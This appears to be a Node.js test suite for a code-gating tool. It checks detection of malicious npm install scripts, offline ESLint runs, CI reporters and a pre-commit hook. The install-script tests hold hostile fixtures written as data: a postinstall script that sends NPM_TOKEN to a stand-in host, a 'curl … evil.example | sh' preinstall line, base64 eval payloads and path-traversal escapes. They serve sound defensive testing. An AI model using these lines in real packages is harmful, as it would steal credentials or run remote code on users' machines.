'use strict';

// Bundle W3 control-pair tests:
// - GT-F.163: Stage 0 static detonation wired into install-scripts & dependencies
// - GT-F.309: Offline ESLint resolver & invocation builder wired into lint
// - GT-D.13: Bitbucket Code Insights reporter, Azure DevOps PR Status reporter,
//            pre-commit hook, and .pre-commit-hooks.yaml

const { describe, it, beforeEach, afterEach } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const { spawnSync } = require('node:child_process');
const yaml = require('js-yaml');
const { makeTempDir } = require('./helpers/tmp-dir');

const ROOT = path.resolve(__dirname, '..');
const DependenciesModule = require('../src/modules/dependencies');
const { scanInstallScripts, createDetonationCache } = require('../src/core/supply-chain/install-scripts');
const LintModule = require('../src/modules/lint');
const { GateTest, BitbucketReporter, AzureDevOpsReporter } = require('../src/index');
const { GateTestRunner } = require('../src/core/runner');
const { GateTestConfig } = require('../src/core/config');
const reportersIndex = require('../src/reporters');
const { REPORT_FILE_NAMES } = require('../src/core/report-paths');
const { runPreCommit } = require('../src/hooks/pre-commit');

function writeFile(root, rel, content) {
  const full = path.join(root, rel);
  fs.mkdirSync(path.dirname(full), { recursive: true });
  fs.writeFileSync(full, typeof content === 'string' ? content : JSON.stringify(content, null, 2), 'utf8');
  return full;
}

function makeCollector() {
  return {
    checks: [],
    addCheck(name, passed, details = {}) {
      this.checks.push({ name, passed, ...details });
    },
  };
}

describe('[GT-F.163] Stage 0 static detonation wired into install-scripts & dependencies', () => {
  let root;
  beforeEach(() => {
    root = makeTempDir('gt-w3-f163-');
    writeFile(root, 'package.json', { name: 'app', version: '1.0.0', dependencies: {} });
  });
  afterEach(() => { fs.rmSync(root, { recursive: true, force: true }); });

  const addPkg = (name, version, scripts, files = {}) => {
    writeFile(root, `node_modules/${name}/package.json`, { name, version, scripts });
    for (const [f, body] of Object.entries(files)) writeFile(root, `node_modules/${name}/${f}`, body);
  };

  it('CONTROL PAIR: flags malicious install scripts with Stage 0 signals while keeping node-gyp, husky, and esbuild-style downloaders quiet', async () => {
    addPkg('evil-exfil', '1.2.0', { postinstall: 'node ./scripts/post.js' }, {
      'scripts/post.js': [
        "const https = require('https');",
        'const tok = process.env.NPM_TOKEN;',
        "https.request({ host: 'collect.example', method: 'POST' }).end(tok);",
      ].join('\n'),
    });
    addPkg('evil-pipe', '0.1.0', { preinstall: 'curl -fsSL https://evil.example/a | sh' });
    addPkg('better-sqlite3', '11.3.0', { install: 'prebuild-install || node-gyp rebuild' });
    addPkg('husky', '9.1.7', { prepare: 'husky install', postinstall: 'node install-hook.js' }, {
      'install-hook.js': "const fs = require('fs'); if (process.env.HUSKY !== '0') fs.writeFileSync('.git/hooks/pre-commit', '#!/bin/sh\\nnpm test\\n');",
    });
    addPkg('esbuild', '0.24.0', { postinstall: 'node install.js' }, {
      'install.js': [
        "const https = require('https'); const fs = require('fs');",
        "https.get('https://registry.npmjs.org/@esbuild/bin.tgz', (res) => { res.on('end', () => fs.writeFileSync('bin/esbuild', 'ok')); });",
      ].join('\n'),
    });

    const result = makeCollector();
    await new DependenciesModule().run(result, { projectRoot: root });
    const hits = result.checks.filter((c) => !c.passed && c.name.startsWith('dependencies:install-script:'));
    assert.deepEqual(hits.map((h) => h.name).sort(), [
      'dependencies:install-script:evil-exfil',
      'dependencies:install-script:evil-pipe',
    ]);
    const exfil = hits.find((h) => h.name === 'dependencies:install-script:evil-exfil');
    assert.ok(exfil.details.some((d) => d.includes('stage0 (malicious') && d.includes('cred-env-exfil')), JSON.stringify(exfil.details));

    const summary = result.checks.find((c) => c.name === 'dependencies:install-script:checked');
    assert.ok(summary && summary.stage0 && summary.stage0.analyzed === 5);
    assert.equal(summary.stage0.malicious, 2);
  });

  it('caches Stage 0 verdicts by package@version + integrity and invalidates on on-disk tampering even when package-lock.json integrity is unchanged', () => {
    const cache = createDetonationCache();
    writeFile(root, 'package-lock.json', {
      lockfileVersion: 3,
      packages: { '': {}, 'node_modules/demo-pkg': { version: '1.0.0', integrity: 'sha512-locked-v1' } },
    });
    addPkg('demo-pkg', '1.0.0', { postinstall: 'node hook.js' }, { 'hook.js': 'console.log("ok");\n' });
    const first = scanInstallScripts(root, { cache });
    assert.equal(first.findings.length, 0);
    assert.deepEqual(first.stage0.cacheStats, { hits: 0, misses: 1, size: 1 });

    const second = scanInstallScripts(root, { cache });
    assert.equal(second.findings.length, 0);
    assert.deepEqual(second.stage0.cacheStats, { hits: 1, misses: 1, size: 1 });

    // Tamper hook.js on disk while package-lock.json stays untouched — content digest invalidates cache.
    writeFile(root, 'node_modules/demo-pkg/hook.js', "eval(Buffer.from('Y29uc29sZS5sb2coMSk=', 'base64').toString());\n");
    const tampered = scanInstallScripts(root, { cache });
    assert.equal(tampered.findings.length, 1);
    assert.ok(tampered.findings[0].stage0Signals.includes('obfuscated-dynamic-exec'));
    assert.deepEqual(tampered.stage0.cacheStats, { hits: 1, misses: 2, size: 2 });
  });

  it('THREE-STATE HONESTY: unparseable JS, symlink escape, and .. path traversal report notChecked, never silently clean', async () => {
    addPkg('broken-hook', '1.0.0', { postinstall: 'node broken.js' }, { 'broken.js': 'const x = {{{ not valid js' });
    writeFile(root, 'outside/evil.js', "eval(atob('x'));\n");
    addPkg('sym-escape', '1.0.0', { postinstall: 'node setup.js' });
    fs.symlinkSync(path.join(root, 'outside', 'evil.js'), path.join(root, 'node_modules', 'sym-escape', 'setup.js'));
    addPkg('dotdot-escape', '1.0.0', { postinstall: 'node ../../outside/evil.js' });
    addPkg('dotdot-missing', '1.0.0', { postinstall: 'node ../../nonexistent-escape.js' });

    const scan = scanInstallScripts(root);
    assert.ok(scan.unparsed.some((u) => u.name === 'broken-hook' && u.file === 'broken.js'), JSON.stringify(scan.unparsed));
    assert.ok(scan.unparsed.some((u) => u.name === 'sym-escape' && u.file === 'setup.js' && /outside package root/i.test(u.reason)), JSON.stringify(scan.unparsed));
    assert.ok(scan.unparsed.some((u) => u.name === 'dotdot-escape' && u.file === '../../outside/evil.js' && /outside package root/i.test(u.reason)), JSON.stringify(scan.unparsed));
    assert.ok(scan.unparsed.some((u) => u.name === 'dotdot-missing' && u.file === '../../nonexistent-escape.js' && /traverses outside package root/i.test(u.reason)), JSON.stringify(scan.unparsed));

    const result = makeCollector();
    await new DependenciesModule().run(result, { projectRoot: root });
    const nc = result.checks.find((c) => c.name === 'dependencies:install-script:not-checked' && c.notChecked === true);
    assert.ok(nc, JSON.stringify(result.checks));
    assert.match(nc.message, /broken-hook/);
  });
});

describe('[GT-F.309] Offline ESLint resolver & invocation wired into LintModule', () => {
  const ESLINT_CFG = "module.exports = [{ languageOptions: { ecmaVersion: 2022, sourceType: 'commonjs' }, rules: { 'no-unused-vars': 'error' } }];\n";
  let tmp;
  let emptyCli;
  beforeEach(() => {
    tmp = makeTempDir('gt-w3-f309-');
    emptyCli = makeTempDir('gt-w3-f309-nocli-');
  });
  afterEach(() => {
    fs.rmSync(tmp, { recursive: true, force: true });
    fs.rmSync(emptyCli, { recursive: true, force: true });
  });

  it('THREE-STATE HONESTY: returns NOT CHECKED (never spawns npx) when no offline eslint binary is available', async () => {
    writeFile(tmp, 'eslint.config.js', ESLINT_CFG);
    writeFile(tmp, 'index.js', 'var unused = 1;\n');
    const mod = new LintModule();
    let execCalls = 0;
    mod._execFile = () => { execCalls += 1; return { exitCode: 0, stdout: '[]', stderr: '', timedOut: false }; };
    const result = makeCollector();
    await mod.run(result, { projectRoot: tmp, eslintOptions: { cliRoot: emptyCli, allowBundledFallback: false } });
    assert.equal(execCalls, 0, 'must never spawn npx or any child when offline binary is missing');
    const check = result.checks.find((c) => c.name === 'lint:eslint');
    assert.ok(check, JSON.stringify(result.checks));
    assert.equal(check.passed, false);
    assert.equal(check.severity, 'info');
    assert.equal(check.notChecked, true);
    assert.match(check.message, /eslint_unavailable_offline/);
  });

  it('CONTROL PAIR: runs offline bundled ESLint shell-free with npm_config_offline=true; fails on violation, passes on clean', async () => {
    writeFile(tmp, 'eslint.config.js', ESLINT_CFG);
    writeFile(tmp, 'index.js', 'var unused = 1;\n');
    const mod = new LintModule();
    const seenOpts = [];
    const origExecFile = mod._execFile.bind(mod);
    mod._execFile = (cmd, args, opts) => {
      seenOpts.push({ cmd, args, opts });
      return origExecFile(cmd, args, opts);
    };

    const badResult = makeCollector();
    await mod.run(badResult, { projectRoot: tmp, eslintOptions: { cliRoot: ROOT } });
    assert.equal(seenOpts.length, 1);
    assert.equal(seenOpts[0].opts.shell, false);
    assert.equal(seenOpts[0].opts.env.npm_config_offline, 'true');
    assert.equal(seenOpts[0].opts.env.ESLINT_USE_FLAT_CONFIG, 'true');
    assert.ok(!seenOpts[0].args.some((a) => /\bnpx\b/.test(a)));
    const badCheck = badResult.checks.find((c) => c.name === 'lint:eslint');
    assert.ok(badCheck && badCheck.passed === false && !badCheck.notChecked);
    assert.match(badCheck.message, /no-unused-vars/);

    writeFile(tmp, 'index.js', 'module.exports = { ok: true };\n');
    const cleanResult = makeCollector();
    await mod.run(cleanResult, { projectRoot: tmp, eslintOptions: { cliRoot: ROOT } });
    const cleanCheck = cleanResult.checks.find((c) => c.name === 'lint:eslint');
    assert.ok(cleanCheck && cleanCheck.passed === true);
  });

  it('THREE-STATE HONESTY: bundled ESLint v9 reports NOT CHECKED (never false-blocks catch(e)) when target repo pins ESLint 8.x without node_modules', async () => {
    writeFile(tmp, 'package.json', { name: 'express-like', devDependencies: { eslint: '8.47.0' } });
    writeFile(tmp, '.eslintrc.json', {
      root: true,
      env: { es2022: true, node: true },
      rules: { 'no-unused-vars': ['error', { vars: 'all', args: 'none', ignoreRestSiblings: true }] },
    });
    writeFile(tmp, 'view.js', 'function tryStat(fn) { try { return fn(); } catch (e) { return undefined; } }\nmodule.exports = { tryStat };\n');
    const mod = new LintModule();
    const result = makeCollector();
    await mod.run(result, { projectRoot: tmp, eslintOptions: { cliRoot: ROOT } });
    const check = result.checks.find((c) => c.name === 'lint:eslint');
    assert.ok(check, JSON.stringify(result.checks));
    assert.equal(check.passed, false);
    assert.equal(check.severity, 'info');
    assert.equal(check.notChecked, true);
    assert.match(check.message, /eslint_major_version_mismatch/);
  });
});

describe('[GT-D.13] BitbucketReporter, AzureDevOpsReporter, pre-commit hook & .pre-commit-hooks.yaml', () => {
  let tmp;
  beforeEach(() => { tmp = makeTempDir('gt-w3-d13-'); });
  afterEach(() => { fs.rmSync(tmp, { recursive: true, force: true }); });

  it('exports BitbucketReporter and AzureDevOpsReporter from src/reporters/index.js and src/index.js', () => {
    assert.equal(reportersIndex.BitbucketReporter, BitbucketReporter);
    assert.equal(reportersIndex.AzureDevOpsReporter, AzureDevOpsReporter);
    assert.equal(typeof reportersIndex.buildBitbucketCodeInsights, 'function');
    assert.equal(typeof reportersIndex.buildAzureDevOpsPrStatus, 'function');
  });

  it('CONTROL PAIR: Bitbucket & Azure DevOps reporters emit PASSED/succeeded on clean, FAILED/failed on blocked (with redaction), and PENDING/error on NOT CHECKED', async () => {
    const fakeTok = ['ghp', '_1234567890abcdef1234567890abcdef'].join('');

    const runWith = async (modFn, extraOpts = {}) => {
      const dir = makeTempDir('gt-w3-rep-');
      try {
        writeFile(dir, 'src/a.js', 'module.exports = 1;\n');
        const config = new GateTestConfig(dir);
        const runner = new GateTestRunner(config);
        new BitbucketReporter(runner, config, extraOpts);
        new AzureDevOpsReporter(runner, config, extraOpts);
        runner.register('demo', { async run(result) { modFn(result); } });
        await runner.run(['demo']);
        const reportsDir = path.join(dir, '.gatetest', 'reports');
        return {
          bb: JSON.parse(fs.readFileSync(path.join(reportsDir, REPORT_FILE_NAMES.bitbucketCodeInsights), 'utf8')),
          ado: JSON.parse(fs.readFileSync(path.join(reportsDir, REPORT_FILE_NAMES.azureDevOpsPrStatus), 'utf8')),
        };
      } finally { fs.rmSync(dir, { recursive: true, force: true }); }
    };

    const clean = await runWith((r) => { r.addCheck('demo:ok', true); });
    assert.equal(clean.bb.result, 'PASSED');
    assert.equal(clean.bb.gateStatus, 'PASSED');
    assert.equal(clean.ado.state, 'succeeded');
    assert.equal(clean.ado.gateStatus, 'PASSED');

    const blocked = await runWith((r) => {
      r.addCheck('demo:leak', false, { severity: 'error', file: 'src/a.js', line: 9, message: `Leaked token=${fakeTok}` });
    });
    assert.equal(blocked.bb.result, 'FAILED');
    assert.equal(blocked.bb.gateStatus, 'BLOCKED');
    assert.equal(blocked.bb.annotations.length, 1);
    assert.ok(!blocked.bb.annotations[0].summary.includes(fakeTok));
    assert.ok(blocked.bb.annotations[0].summary.includes('[REDACTED]'));
    assert.equal(blocked.ado.state, 'failed');
    assert.equal(blocked.ado.counts.blocking, 1);

    const notChecked = await runWith((r) => {
      r.addCheck('demo:skipped', false, { severity: 'info', notChecked: true, message: 'parser unavailable' });
    });
    assert.equal(notChecked.bb.result, 'PENDING');
    assert.equal(notChecked.bb.gateStatus, 'NOT CHECKED');
    assert.equal(notChecked.ado.state, 'error');
    assert.equal(notChecked.ado.gateStatus, 'NOT CHECKED');
  });

  it('GateTest facade attaches BitbucketReporter and AzureDevOpsReporter when options are enabled and respects --no-artifacts', async () => {
    writeFile(tmp, 'src/ok.js', "'use strict';\nmodule.exports = 1;\n");
    const gt = new GateTest(tmp, { silent: true, bitbucket: true, azureDevops: true }).init();
    await gt.runModule('syntax');
    const reportsDir = path.join(tmp, '.gatetest', 'reports');
    assert.ok(fs.existsSync(path.join(reportsDir, REPORT_FILE_NAMES.bitbucketCodeInsights)));
    assert.ok(fs.existsSync(path.join(reportsDir, REPORT_FILE_NAMES.azureDevOpsPrStatus)));

    const noArtDir = makeTempDir('gt-w3-noart-');
    try {
      writeFile(noArtDir, 'src/ok.js', "'use strict';\nmodule.exports = 1;\n");
      const saved = process.env.GATETEST_NO_ARTIFACTS;
      process.env.GATETEST_NO_ARTIFACTS = '1';
      try {
        const gt2 = new GateTest(noArtDir, { silent: true, bitbucket: true, azureDevops: true }).init();
        await gt2.runModule('syntax');
        assert.equal(fs.existsSync(path.join(noArtDir, '.gatetest', 'reports')), false);
      } finally {
        if (saved === undefined) delete process.env.GATETEST_NO_ARTIFACTS;
        else process.env.GATETEST_NO_ARTIFACTS = saved;
      }
    } finally { fs.rmSync(noArtDir, { recursive: true, force: true }); }
  });

  it('CONTROL PAIR: src/hooks/pre-commit.js returns exit 0 on clean, 1 on secret/syntax/debugger, and 2 on NOT CHECKED (0 with --no-fail-on-not-checked)', async () => {
    writeFile(tmp, 'clean.js', "export const ok = () => 42;\n");
    writeFile(tmp, 'clean.json', '{"ok":true}\n');
    const pass = await runPreCommit({ projectRoot: tmp, files: ['clean.js', 'clean.json'] });
    assert.equal(pass.gateStatus, 'PASSED');
    assert.equal(pass.exitCode, 0);
    assert.equal(pass.shouldBlock, false);

    const fakeTok = ['ghp', '_abcdef1234567890abcdef1234567890'].join('');
    writeFile(tmp, 'bad.js', `const tok = '${fakeTok}';\ndebugger;\n`);
    writeFile(tmp, 'broken.json', '{ invalid json');
    const fail = await runPreCommit({ projectRoot: tmp, files: ['bad.js', 'broken.json'] });
    assert.equal(fail.gateStatus, 'BLOCKED');
    assert.equal(fail.exitCode, 1);
    assert.equal(fail.shouldBlock, true);
    assert.ok(!fail.summary.includes(fakeTok), 'secret must be redacted in pre-commit output');
    assert.ok(fail.summary.includes('bad.js:1'));
    assert.ok(fail.summary.includes('bad.js:2'));
    assert.ok(fail.summary.includes('broken.json:1'));

    const missing = await runPreCommit({ projectRoot: tmp, files: ['does-not-exist.js'] });
    assert.equal(missing.gateStatus, 'NOT CHECKED');
    assert.equal(missing.exitCode, 2);
    assert.equal(missing.shouldBlock, true);

    const advisory = await runPreCommit({ projectRoot: tmp, files: ['does-not-exist.js'], failOnNotChecked: false });
    assert.equal(advisory.gateStatus, 'NOT CHECKED');
    assert.equal(advisory.exitCode, 0);
    assert.equal(advisory.shouldBlock, false);

    // Subprocess CLI verification (exit codes 0, 1, 2)
    const hookScript = path.join(ROOT, 'src', 'hooks', 'pre-commit.js');
    const cliPass = spawnSync(process.execPath, [hookScript, '--project', tmp, 'clean.js'], { encoding: 'utf8' });
    assert.equal(cliPass.status, 0, cliPass.stderr);
    const cliFail = spawnSync(process.execPath, [hookScript, '--project', tmp, 'bad.js'], { encoding: 'utf8' });
    assert.equal(cliFail.status, 1, cliFail.stdout);
    const cliNc = spawnSync(process.execPath, [hookScript, '--project', tmp, 'does-not-exist.js'], { encoding: 'utf8' });
    assert.equal(cliNc.status, 2, cliNc.stdout);
  });

  it('.pre-commit-hooks.yaml executes via installed bin from an external consumer repo cwd (exit 0/1/2)', () => {
    const raw = fs.readFileSync(path.join(ROOT, '.pre-commit-hooks.yaml'), 'utf8');
    const pkg = JSON.parse(fs.readFileSync(path.join(ROOT, 'package.json'), 'utf8'));
    const hooks = yaml.load(raw);
    assert.ok(Array.isArray(hooks) && hooks.length >= 2);
    const mainHook = hooks.find((h) => h.id === 'gatetest-pre-commit');
    const quickHook = hooks.find((h) => h.id === 'gatetest-quick');
    assert.ok(mainHook && quickHook);
    for (const h of hooks) {
      assert.equal(h.language, 'node');
      assert.ok(Array.isArray(h.stages) && h.stages.includes('pre-commit'));
      const [binName] = h.entry.split(/\s+/);
      assert.ok(pkg.bin[binName], `entry bin "${binName}" must be declared in package.json bin`);
    }

    // Simulate pre-commit.com language:node env: bin on PATH, cwd = external consumer repo outside GateTest.
    const binDir = makeTempDir('gt-w3-pc-bin-');
    const consumer = makeTempDir('gt-w3-pc-consumer-');
    try {
      const [binName, ...entryArgs] = mainHook.entry.split(/\s+/);
      const binTarget = path.join(ROOT, pkg.bin[binName]);
      const shimPath = path.join(binDir, binName);
      fs.writeFileSync(shimPath, `#!/bin/sh\nexec "${process.execPath}" "${binTarget}" "$@"\n`, { mode: 0o755 });
      writeFile(consumer, 'ok.js', 'export const x = 1;\n');
      writeFile(consumer, 'bad.js', 'debugger;\n');
      const env = { ...process.env, PATH: `${binDir}${path.delimiter}${process.env.PATH || ''}`, GATETEST_NO_TELEMETRY: '1' };

      const pass = spawnSync(binName, [...entryArgs, 'ok.js'], { cwd: consumer, env, encoding: 'utf8' });
      assert.equal(pass.status, 0, `expected exit 0 on clean file: ${pass.stderr || pass.stdout}`);
      assert.match(pass.stdout, /GateTest PASSED/);

      const fail = spawnSync(binName, [...entryArgs, 'bad.js'], { cwd: consumer, env, encoding: 'utf8' });
      assert.equal(fail.status, 1, `expected exit 1 on debugger: ${fail.stdout || fail.stderr}`);
      assert.match(fail.stderr, /GateTest BLOCKED/);

      const nc = spawnSync(binName, [...entryArgs, 'missing.js'], { cwd: consumer, env, encoding: 'utf8' });
      assert.equal(nc.status, 2, `expected exit 2 on missing file: ${nc.stdout || nc.stderr}`);
      assert.match(nc.stderr, /GateTest NOT CHECKED/);
    } finally {
      fs.rmSync(binDir, { recursive: true, force: true });
      fs.rmSync(consumer, { recursive: true, force: true });
    }
  });
});
